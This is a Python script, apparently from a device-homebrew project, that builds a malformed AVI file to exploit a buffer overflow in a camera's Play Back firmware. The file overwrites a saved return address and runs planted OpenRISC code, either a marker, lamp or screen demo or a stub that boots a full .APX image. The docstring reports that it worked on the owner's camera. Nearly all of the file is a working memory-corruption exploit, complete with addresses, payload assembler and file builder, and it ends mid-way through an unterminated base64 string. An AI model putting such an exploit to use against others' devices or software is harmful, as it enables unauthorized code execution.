#!/usr/bin/env python3
"""Build the code-launch / image-launch AVI of ../video-codelaunch.md.

    python3 mkcodelaunch.py OUT.avi [APX] [--marker|--lamp] [--on-play] [--clean-sp] [--no-timer-retry] [--capture]

A single malformed AVI that, opened (or played) in the stock firmware's Play Back page, overruns the
first frame buffer, redirects a saved return address, and runs our own OpenRISC code in RAM.

Two modes, chosen by whether an APX path is given:

  * no APX -- run a small bit of our own code planted at CODE_ADDR.  By default it paints six grey
    bands on the LCD (a synthetic test pattern the stock firmware never draws); --marker only writes
    0xdeadbeef to 0x023a0000 and spins (the minimal proof our code ran); --lamp lights the lamp (PB0)
    through the stock GPIO helpers.  All three mask interrupts (SPR 0x18) and feed the watchdog.

  * with APX -- launch a whole .APX image: lay its full RAM image into the overflow so the read
    deposits it across RAM, then jump to its entry.  The stub normalises the SDK clock-init
    preconditions first (see launch_stub).  --clean-sp sets a fresh SP; --no-timer-retry uses the
    single (hardware-dropped) timer write instead of the write-poll retry loop.  --capture first saves
    the registers and the top of the stack at CAPTURE, for tools/apxd.py to read once the image runs.

--on-play puts the oversized chunk on a later frame so it fires when the clip is PLAYED, not when the
Play Back page opens (which only previews frame 0).  Frame 0 is then a real thumbnail (THUMBNAIL_JPEG,
shown as the preview), and valid filler frames surround the chunk so the earlier frame decodes cleanly.

On a card the file must be VIDEO/MOV00001.AVI (MOV and five digits).

RAN ON THE CAMERA (owner, 2026-12-23): --marker froze the Play Back menu without rebooting (RAM code
execution through a single file); --lamp lit the lamp; an APX launch booted the full Rust `demo` (menu
+ keys), which also solves the screen; and --on-play fired both on play instead of on page open.  So
the magic numbers (FRAME_BUFFER, CODE_ADDR, RETURN_SLOT, RETURN_SLOT_PLAY) transfer from emu unchanged.
The band-draw (compositor sequence) does NOT transfer -- the draw build rebooted the camera.  See the
write-up and ../CAMERA-TESTS.md (V3) before any camera run.
"""
import base64 as _base64
import struct
import sys

# --- RAM layout, as the stock player uses it (confirmed on the camera) --------------------------
FRAME_BUFFER = 0x02151e00   # first video frame buffer (../video-parser.md, finding 1)
PAYLOAD_AT   = 0x02151e08   # where the '00dc' chunk data actually lands (buffer + 8)
RAM_END      = 0x02400000   # DDR end; writes past here are dropped
CODE_ADDR = 0x02152000 # where we plant our code (low in the buffer, never a return slot)
# The word the sector read (0x02036500) takes as its return address, once memcpy has reloaded its stack
# pointer from our filler, 8 bytes too low.  The real slots are 8 higher: 0x023ffeb4 and 0x023fff1c.
RETURN_SLOT    = 0x023ffeac # on PAGE OPEN (frame 0 preview); measured
RETURN_SLOT_PLAY = 0x023fff14 # while PLAYING frame ON_PLAY_FRAME (measured; stable for the thumbnail filler)
CAPTURE        = 0x023f0000 # --capture: r0..r31 (r9 holds this address instead), CAPTURE_MAGIC at +0x80, the top 512 bytes of RAM at +0x100
CAPTURE_MAGIC  = 0x5354434b # "STCK"
CAPTURE_LEN    = 0x300
ON_PLAY_FRAME  = 2          # even frame -> buffer A at FRAME_BUFFER, so the same CODE_ADDR/layout as frame 0


# --- tiny OpenRISC assembler (little-endian words, NO branch delay slots) -----------------------
class Asm:
    def __init__(s):
        s.ins, s.lab = [], {}

    def label(s, n):
        s.lab[n] = len(s.ins) * 4

    def _e(s, f):
        s.ins.append(f)

    def movhi(s, d, i):     s._e(lambda pc: (6 << 26) | (d << 21) | (i & 0xffff))
    def ori(s, d, a, i):    s._e(lambda pc: (0x2a << 26) | (d << 21) | (a << 16) | (i & 0xffff))
    def and_(s, d, a, b):   s._e(lambda pc: (0x38 << 26) | (d << 21) | (a << 16) | (b << 11) | 3)
    def addi(s, d, a, i):   s._e(lambda pc: (0x27 << 26) | (d << 21) | (a << 16) | (i & 0xffff))
    def sw(s, off, a, b):   s._e(lambda pc: (0x35 << 26) | (((off & 0xffff) >> 11 & 0x1f) << 21) | (a << 16) | (b << 11) | (off & 0x7ff))
    def lwz(s, d, a, i):    s._e(lambda pc: (0x21 << 26) | (d << 21) | (a << 16) | (i & 0xffff))
    def sfltu(s, a, b):     s._e(lambda pc: (0x39 << 26) | (4 << 21) | (a << 16) | (b << 11))
    def sfeq(s, a, b):      s._e(lambda pc: (0x39 << 26) | (0 << 21) | (a << 16) | (b << 11))
    def sub(s, d, a, b):    s._e(lambda pc: (0x38 << 26) | (d << 21) | (a << 16) | (b << 11) | 2)
    def bf(s, n):           s._e(lambda pc: (4 << 26) | (((s.lab[n] - pc) >> 2) & ((1 << 26) - 1)))
    def j(s, n):            s._e(lambda pc: (0 << 26) | (((s.lab[n] - pc) >> 2) & ((1 << 26) - 1)))
    def jabs(s, a):         s._e(lambda pc: (0 << 26) | (((a - (CODE_ADDR + pc)) >> 2) & ((1 << 26) - 1)))
    def nop(s):             s._e(lambda pc: 0x15000000)
    def mfspr(s, d, a, k):  s._e(lambda pc: (0x2d << 26) | (d << 21) | (a << 16) | (k & 0xffff))
    def mtspr(s, a, b, k):  s._e(lambda pc: (0x30 << 26) | (((k >> 11) & 0x1f) << 21) | (a << 16) | (b << 11) | (k & 0x7ff))

    def li(s, d, v):        # load a 32-bit constant
        s.movhi(d, (v >> 16) & 0xffff)
        if v & 0xffff:
            s.ori(d, d, v & 0xffff)

    def bytes(s):
        return b''.join(struct.pack('<I', f(i * 4) & 0xffffffff) for i, f in enumerate(s.ins))


def _ints_off(s):
    # status/enable register is 0x18 on this chip (re/interrupts.md, measured), NOT 0x11.
    # Clear bits 1,2 (TEE|IEE = ~6): mask both interrupt vectors so nothing else runs while we spin.
    s.mfspr(3, 0, 0x18); s.li(4, 0xfffffff9); s.and_(3, 3, 4); s.mtspr(0, 3, 0x18)


def _marker(s):
    s.li(1, 0x02300000)                               # clean SP, well inside RAM
    s.li(3, 0x023a0000); s.li(4, 0xdeadbeef); s.sw(0, 3, 4)   # *0x023a0000 = 0xdeadbeef


def _fill(s, dst, end, val):
    s.li(10, dst); s.li(11, end); s.li(12, val)
    s.label(f'f{dst:x}')
    s.sw(0, 10, 12); s.addi(10, 10, 4); s.sfltu(10, 11); s.bf(f'f{dst:x}')


def _spr(s, spr, val):
    s.ori(13, 0, spr); s.li(14, val); s.mtspr(13, 14, 0)


def _call(s, func):
    # Call a stock-firmware routine: set r9 (return address) to the instruction right after the
    # jump, then jump.  OpenRISC here has no delay slot, and the callee returns with l.jr r9.
    ret = CODE_ADDR + (len(s.ins) + 3) * 4        # after movhi, ori, jabs
    s.movhi(9, (ret >> 16) & 0xffff); s.ori(9, 9, ret & 0xffff); s.jabs(func)


def payload(draw=True, lamp=False):
    """The OpenRISC code we run after the redirect.  Returns raw bytes placed at CODE_ADDR."""
    s = Asm()
    _ints_off(s)
    _marker(s)
    if lamp:
        # Visible proof: light the lamp (PB0, active high) through the stock GPIO helpers, with
        # mask 0x01 so only pin 0 is touched -- never the printer pins PB5/PB6 on the same bank.
        s.li(3, 1); s.li(4, 1); s.li(5, 0); s.li(6, 0); _call(s, 0x0203300c)   # configure PB0 output
        s.li(3, 1); s.li(4, 1); s.li(5, 1); _call(s, 0x02033238)               # drive PB0 high
    elif draw:
        # NV21 luma plane 0x02094a00 (240 x 320): six grey bands, 12800 bytes each.
        base = 0x02094a00
        for i, g in enumerate((0xff, 0xd0, 0xa0, 0x70, 0x40, 0x18)):
            _fill(s, base + i * 12800, base + (i + 1) * 12800, (g << 24) | (g << 16) | (g << 8) | g)
        _fill(s, 0x020a7600, 0x020b0c00, 0x80808080)       # chroma plane, neutral grey
        # programme the compositor read-out and fire one composite
        for spr, val in ((0xc810, 0x013f00ef), (0xc828, 0x02094a00), (0xc82c, 0x3c),
                         (0xc830, 0x020a7600), (0xc834, 0x3c), (0xc818, 0x00052081),
                         (0xc804, 7), (0xc808, 1), (0xc80c, 1), (0xa854, 0x000257ff), (0xc800, 1)):
            _spr(s, spr, val)
        s.ori(3, 0, 2); s.ori(4, 0, 0xa800); s.mtspr(4, 3, 0)   # SPR 0xa800 = 2 : start readout
    # Watchdog-safe spin: feed the watchdog every iteration with the stock's own write
    # (SPR 0x880c = 0x00050000|selector; selector 5, the stock default). A bare spin lets the
    # 7 s watchdog reset the camera even after our code takes control (re/interrupts.md, watchdog.c).
    s.label('spin')
    _spr(s, 0x880c, 0x00050005)
    s.j('spin'); s.nop()
    return s.bytes()


def _capture(s):
    # r9 is the only register whose value we know (it brought us here), so it is the one we give up.
    s.li(9, CAPTURE)
    for r in range(32):
        s.sw(4 * r, 9, r)
    s.li(12, CAPTURE_MAGIC); s.sw(0x80, 9, 12)
    s.li(10, RAM_END - 0x200); s.li(11, RAM_END)
    s.label('cap')
    s.lwz(12, 10, 0); s.sw(0x100, 9, 12)
    s.addi(10, 10, 4); s.addi(9, 9, 4); s.sfltu(10, 11); s.bf('cap')


def launch_stub(entry, clean_sp=False, mask_ints=True, fix_timer=True, timer_retry=True, capture=False):
    """OpenRISC stub at CODE_ADDR that normalises the clock preconditions then jumps to the image.

    mask_ints: clear TEE|IEE (SPR 0x18 bits 1,2).  The stock firmware leaves external interrupts on
    and its sources live, but the image's crt0 installs its own vector 0x50 only later in
    apx_runtime_init; a stock interrupt in that window would vector through a stale handler.  The
    image re-enables interrupts itself once ready.

    fix_timer: normalise the hardware timer to what apx_clock_init() demands -- control SPR 0x9800 =
    0x721, period SPR 0x9808 = 0x3fff.  A BootROM launch leaves exactly that; the RUNNING stock
    firmware leaves 0x9800 = 0x3809, which apx_clock_init rejects, so the image bails before main.

    timer_retry: the 0x9800 write is in the 32 kHz domain and is dropped until accepted ~1 ms later,
    so write it in the SDK's loop (up to 768 attempts, each polling readback for ~4 ms via the 0x9804
    counter, feeding the watchdog between).  The single-write form (timer_retry=False) is what
    rebooted the camera.
    """
    s = Asm()
    if capture:
        _capture(s)
    if mask_ints:
        s.mfspr(3, 0, 0x18); s.li(4, 0xfffffff9); s.and_(3, 3, 4); s.mtspr(0, 3, 0x18)
    _spr(s, 0x880c, 0x00050005)                          # feed the watchdog up front (stock reload)
    if fix_timer:
        _spr(s, 0x9808, 0x3fff)                          # timer period: plain write
        if timer_retry:
            s.li(16, 768)        # attempts remaining
            s.li(20, 0x721)      # target timer-control value
            s.li(18, 0x3fff)     # 14-bit counter / period mask
            s.li(23, 131)        # ~4 ms in 0x9804 ticks
            s.label('tw_outer')
            s.li(13, 0x9800); s.mtspr(13, 20, 0)                  # write SPR 0x9800 = 0x721
            s.mfspr(17, 0, 0x9804); s.and_(17, 17, 18)            # start = counter & 0x3fff
            s.label('tw_inner')
            s.mfspr(19, 0, 0x9800); s.sfeq(19, 20); s.bf('tw_done')   # readback == 0x721 -> done
            s.mfspr(19, 0, 0x9804); s.and_(19, 19, 18)            # now = counter & 0x3fff
            s.sub(19, 19, 17); s.and_(19, 19, 18)                 # elapsed = (now-start) & 0x3fff
            s.sfltu(19, 23); s.bf('tw_inner')                     # while elapsed < 131: keep polling
            _spr(s, 0x880c, 0x00050005)                           # 4 ms up: feed watchdog
            s.addi(16, 16, -1)                                    # attempts--
            s.sfltu(0, 16); s.bf('tw_outer')                      # while attempts > 0: retry
            s.label('tw_done')
        else:
            _spr(s, 0x9800, 0x721)                       # single write (dropped on hardware)
    if clean_sp:
        s.li(1, 0x022f0000)
    s.jabs(entry)
    s.nop()
    return s.bytes()


# --- AVI container (no Pillow: the later frames never decode, frame 0 fires first) --------------
W, H, FRAMES = 320, 240, 30


def _chunk(tag, body):
    return tag + struct.pack('<I', len(body)) + body + b'\0' * (len(body) & 1)


def _list(tag, body):
    return _chunk(b'LIST', tag + body)


def _stream(video):
    if video:
        h = b'vidsMJPG' + struct.pack('<IHH8I4h', 0, 0, 0, 0, 1, 10, 0, FRAMES, 65536, 0, 0, 0, 0, W, H)
        f = struct.pack('<IiiHH4sIiiII', 40, W, H, 1, 24, b'MJPG', W * H * 3, 0, 0, 0, 0)
    else:
        h = b'auds\0\0\0\0' + struct.pack('<IHH8I4h', 0, 0, 0, 0, 2, 16000, 0, FRAMES * 800, 8192, 0, 2, 0, 0, 0, 0)
        f = struct.pack('<HHIIHH', 1, 1, 8000, 16000, 2, 16)
    return _list(b'strl', _chunk(b'strh', h) + _chunk(b'strf', f))


def avi(frame0):
    """Page-open AVI: frame0 is the oversized first-frame data; the later frames are 1-byte dummies."""
    frames = [frame0] + [b'A' for _ in range(1, FRAMES)]
    snd = bytes(1600)
    head = struct.pack('<14I', 100000, 0, 0, 0x10, FRAMES, 0, 2, 65536, W, H, 0, 0, 0, 0)
    hdr = _list(b'hdrl', _chunk(b'avih', head) + _stream(True) + _stream(False))
    body, idx = b'', b''
    for i in range(FRAMES):
        for tag, data in ((b'00dc', frames[i]), (b'01wb', snd)):
            idx += tag + struct.pack('<III', 0x10, 4 + len(body), len(data))
            body += _chunk(tag, data)
    rest = hdr + _list(b'movi', body) + _chunk(b'idx1', idx)
    return b'RIFF' + struct.pack('<I', len(rest) + 4) + b'AVI ' + rest


def code_frame(draw=True, lamp=False, return_slot=None):
    """The oversized first frame: a self-addressing fill with our code planted and one slot bent.

    Each 4-byte word holds its own landing address ("cookie").  The last 512-byte copy overwrites the
    stack frames of the memcpy doing it and of the sector read that called it.  memcpy then reloads
    its stack pointer from our filler, so the filler must be a valid address near the right one; a
    single constant is not, and the next load faults.  The cookie read there is 8 too low, so the
    sector read takes its return address 8 below the real slot: that word is RETURN_SLOT, and we set
    it to CODE_ADDR.  Our code sits at CODE_ADDR, a low address away from the stack.
    """
    n = (RAM_END - FRAME_BUFFER - 8) // 4
    words = [PAYLOAD_AT + 4 * k for k in range(n)]        # cookie = each word's own address

    def off(addr):
        return (addr - PAYLOAD_AT) // 4

    code = payload(draw, lamp)
    code += b'\0' * ((-len(code)) % 4)
    for i in range(len(code) // 4):
        words[off(CODE_ADDR) + i] = struct.unpack('<I', code[4 * i:4 * i + 4])[0]
    slot = RETURN_SLOT if return_slot is None else return_slot
    words[off(slot)] = CODE_ADDR                     # bend the redirected return to our code
    return b''.join(struct.pack('<I', w & 0xffffffff) for w in words)


def launch_frame(apx_path, clean_sp=False, timer_retry=True, return_slot=None, capture=False):
    """The oversized frame for an .APX image: cookie fill, each image range overlaid verbatim (BSS
    zeroed), the launch stub at CODE_ADDR, and one return slot bent to the stub.  Returns
    (frame_bytes, entry, ranges, stub_len)."""
    import importlib.util as _u
    from pathlib import Path as _Path
    repo_tools = str(_Path(__file__).resolve().parent.parent.parent / 'tools')
    if repo_tools not in sys.path:
        sys.path.insert(0, repo_tools)
    import ramlaunch  # provides load_apx (repo tools)

    slot = RETURN_SLOT if return_slot is None else return_slot
    _build, entry, ranges = ramlaunch.load_apx(_Path(apx_path))

    # 1. cookie fill of [PAYLOAD_AT, RAM_END): word at A holds A
    n = (RAM_END - FRAME_BUFFER - 8) // 4
    words = [PAYLOAD_AT + 4 * k for k in range(n)]

    def off(addr):
        return (addr - PAYLOAD_AT) // 4

    # 2. overlay each range's FULL contents verbatim (zeros where no segment -> BSS)
    for address, contents in ranges:
        assert address >= PAYLOAD_AT and address + len(contents) <= RAM_END
        assert len(contents) % 4 == 0 and address % 4 == 0
        for i in range(len(contents) // 4):
            words[off(address) + i] = struct.unpack('<I', contents[4 * i:4 * i + 4])[0]

    # 3. place the stub at CODE_ADDR
    code = launch_stub(entry, clean_sp, timer_retry=timer_retry, capture=capture)
    assert len(code) % 4 == 0
    for i in range(len(code) // 4):
        words[off(CODE_ADDR) + i] = struct.unpack('<I', code[4 * i:4 * i + 4])[0]

    # 4. bend the redirected return to the stub
    words[off(slot)] = CODE_ADDR

    # sanity: stub region must not collide with any image range, nor the slot sit inside one
    stub_lo, stub_hi = CODE_ADDR, CODE_ADDR + len(code)
    for address, contents in ranges:
        assert stub_hi <= address or address + len(contents) <= stub_lo, 'stub collides image'
        assert not (address <= slot < address + len(contents)), 'return slot inside image'
        assert not capture or address + len(contents) <= CAPTURE, 'image covers the capture or the stack'

    return b''.join(struct.pack('<I', w & 0xffffffff) for w in words), entry, ranges, len(code)


# --- trigger on PLAY instead of on page open --------------------------------------------------
# Opening the Play Back page reads only frame 0 (a preview); playing then streams later frames,
# double-buffered (even frame -> buffer A 0x02151e00, odd -> buffer B 0x021d1e00).  Put the blob on
# an even frame >= 2 so it lands in buffer A with the same layout as the frame-0 build, and make the
# other frames a valid thumbnail JPEG so the preview and the earlier frame decode cleanly.  The
# play-path return slot is sensitive to the filler SIZE (a big, detailed frame 0 shifts it); the
# embedded thumbnail below is small enough to keep RETURN_SLOT_PLAY = 0x023fff14 (verified in emu).
# THUMBNAIL_JPEG is the Play Back preview shown for the clip ("PLAY TO LAUNCH"), 320x240 baseline.
THUMBNAIL_JPEG = _base64.b64decode("".join("""
/9j/4AAQSkZJRgABAQAAAQABAAD/2wBDAAYEBQYFBAYGBQYHBwYIChAKCgkJChQODwwQFxQYGBcUFhYaHSUfGhsjHBYWICwgIyYnKSopGR8t
MC0oMCUoKSj/2wBDAQcHBwoIChMKChMoGhYaKCgoKCgoKCgoKCgoKCgoKCgoKCgoKCgoKCgoKCgoKCgoKCgoKCgoKCgoKCgoKCgoKCj/wAAR
CADwAUADASIAAhEBAxEB/8QAHQABAAICAwEBAAAAAAAAAAAAAAYHBAUDCAkCAf/EAEcQAAEDAwMDAQYDBQMGDwAAAAEAAgMEBREGEiEHEzFB
CBQVIlFhMlJxM3KBkqEWF8E3YnOEsbIkKDQ1NkJDdIKRo7O00eH/xAAXAQEBAQEAAAAAAAAAAAAAAAAAAQIE/8QAGxEBAQEBAQEBAQAAAAAA
AAAAAAERAlExIUH/2gAMAwEAAhEDEQA/AOuaIi62BERAREQEREBERAREQEREBERAREQEREBERAREQEREBERAREQEREBERAREQEREBERAREQE
REBERAREQEREBERAREQEREBERAREQEREBERAREQEREBERAREQEREBERAREQEREBERAREQEREBERAREQEREBERAREQEREBERAREQEREBERARE
QEREBERAREQEREBERAREQEREBERAREQEREBERAREQF2P6gezp+2rNEVn5n/Dqx37x2xy/wArQ1/3JeuuC9H1nq4PPLUFiumnbk+gvlBUUNW3
J7czMbgCW7mnw5uWnDhkHHBWtXobqCxWvUVtfQXygp66kdk9uZmdpILdzT5a7DjhwwRngqgeoHs6ftqzRFZ+Z/w6sd+8dscv8rQ1/wByXpO/
R1wRbLUFiumnbk+gvlBUUNW3J7czMbgCW7mnw5uWnDhkHHBWtWgREQEREBERAREQEREBERAREQEREBERAREQEREBERAREQEREBERAREQEREB
ej684F6PrHZBERYVrdQWK16itr6C+UFPXUjsntzMztJBbuafLXYccOGCM8FUD1A9nT9tWaIrPzP+HVjv3jtjl/laGv8AuS9dkEVlsHnlqCxX
TTtyfQXygqKGrbk9uZmNwBLdzT4c3LThwyDjgrWr0N1BYrXqK2voL5QU9dSOye3MzO0kFu5p8tdhxw4YIzwVQPUD2dP21Zois/M/4dWO/eO2
OX+Voa/7kvW536jrgi2WoLFdNO3J9BfKCooatuT25mY3AEt3NPhzctOHDIOOCtatAiIgIiICIiAiIgIiICIiAiIgIiICIiAiIgIiICIiAiIg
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
